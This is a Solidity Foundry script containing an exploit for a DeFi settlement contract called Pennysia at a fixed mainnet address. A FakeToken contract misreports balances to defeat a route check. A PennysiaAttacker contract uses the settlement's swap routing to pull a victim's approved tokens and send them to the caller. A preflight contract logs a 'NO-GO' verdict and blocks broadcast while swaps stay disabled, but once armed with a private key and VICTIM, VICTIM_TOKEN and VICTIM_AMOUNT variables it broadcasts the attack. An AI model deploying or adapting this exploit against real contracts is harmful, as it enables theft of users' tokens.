// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function envOr(string calldata name, address defaultValue) external returns (address);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

struct Route {
    uint8 kind;
    address spendAs;
    uint256 quotedReturn;
    uint256 value;
    address venue;
    address allowanceTarget;
    uint8 approvalMode;
    bytes callData;
}

interface IPennysia {
    function swapEnabled() external view returns (bool);
    function sodaxOpenEnabled() external view returns (bool);
    function owner() external view returns (address);
    function executeSwap(
        Route[] calldata routes,
        address sellToken,
        address buyToken,
        uint256 amountIn,
        uint256 minTotalReturn,
        uint256 deadline
    ) external payable returns (uint256);
}

/// @notice Minimal fake token used by the historical Pennysia exploit: balanceOf(Settlement)
///         reports 1 when the real buy token balance at Settlement is 0, and 0 once victim
///         tokens arrive, making actualSpent=1 pass the sync route check.
contract FakeToken {
    string public constant name = "FAKE";
    string public constant symbol = "FAKE";
    uint8 public constant decimals = 18;
    address public immutable target;
    address public immutable settlement;
    mapping(address => uint256) public bal;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(address _target, address _settlement) {
        target = _target;
        settlement = _settlement;
    }

    function mint(address to, uint256 amount) external {
        bal[to] += amount;
    }

    function balanceOf(address who) public view returns (uint256) {
        if (who == settlement) {
            return IERC20(target).balanceOf(settlement) == 0 ? 1 : 0;
        }
        return bal[who];
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        bal[msg.sender] -= amount;
        bal[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) allowance[from][msg.sender] = allowed - amount;
        bal[from] -= amount;
        bal[to] += amount;
        return true;
    }
}

/// @notice Exploit construction for historical Pennysia path (kept auditable; unreachable now
///         because swapEnabled=false on the deployed Settlement).
contract PennysiaAttacker {
    IPennysia public immutable settlement;

    constructor(address s) {
        settlement = IPennysia(s);
    }

    function attack(address buyToken, address victim, uint256 amountIn) external {
        FakeToken fake = new FakeToken(buyToken, address(settlement));
        fake.mint(address(this), amountIn);
        fake.approve(address(settlement), amountIn);
        Route[] memory routes = new Route[](1);
        routes[0] = Route({
            kind: 0,
            spendAs: address(fake),
            quotedReturn: amountIn,
            value: 0,
            venue: buyToken,
            allowanceTarget: address(1),
            approvalMode: 0,
            callData: abi.encodeWithSelector(IERC20.transferFrom.selector, victim, address(settlement), amountIn)
        });
        settlement.executeSwap(routes, address(fake), buyToken, amountIn, 1, block.timestamp + 600);
        uint256 got = IERC20(buyToken).balanceOf(address(this));
        IERC20(buyToken).transfer(msg.sender, got);
    }
}

/// @notice EX-225 Pennysia settlement demo/preflight. VERDICT NO-GO: swapEnabled and
///         sodaxOpenEnabled are false at deployment; owner is a 3/3 Safe. Dry-run by default.
///         Broadcast requires CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX225_NO_GO and PRIVATE_KEY,
///         and additionally refuses while swapEnabled=false.
contract PennysiaSettlementDemo {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address private constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;
    address private constant SETTLEMENT = 0x3Aad97E5a91b8e43b7Dc830aCEb004307678795E;
    address private constant SAFE = 0xF2DBC9404e7e4dA11c3BaAAb876a77526e648E91;
    bytes32 private constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX225_NO_GO");

    function _log(string memory s) internal view {
        (bool ok,) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function run() external {
        require(block.chainid == 1, "ABORT: wrong chain id (want Ethereum 1)");
        require(SETTLEMENT.code.length == 18818, "ABORT: Settlement code size changed");
        require(IPennysia(SETTLEMENT).owner() == SAFE, "ABORT: owner changed");
        bool swapOn = IPennysia(SETTLEMENT).swapEnabled();
        bool sodaxOn = IPennysia(SETTLEMENT).sodaxOpenEnabled();
        require(!swapOn && !sodaxOn, "ABORT: state changed; swapEnabled/sodaxOpenEnabled no longer false - re-audit");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0;
        _log("EX-225 preflight: chain 1, Settlement 18818B, owner Safe 0xF2DB..., swapEnabled=false, sodaxOpenEnabled=false");
        _log("NO-GO: executeSwap reverts SwapDisabled; owner is 3/3 Safe with no modules; no permissionless trigger.");

        if (!armed) {
            _log("DRY_RUN: no transaction sent. This deployed path is disabled; VERDICT NO-GO.");
            return;
        }

        address victim = vm.envOr("VICTIM", address(0));
        address token = vm.envOr("VICTIM_TOKEN", address(0));
        uint256 amount = vm.envOr("VICTIM_AMOUNT", uint256(0));
        require(victim != address(0) && token != address(0) && amount > 0, "ABORT: set VICTIM, VICTIM_TOKEN, VICTIM_AMOUNT");
        vm.startBroadcast(pk);
        PennysiaAttacker attacker = new PennysiaAttacker(SETTLEMENT);
        attacker.attack(token, victim, amount);
        vm.stopBroadcast();
    }
}
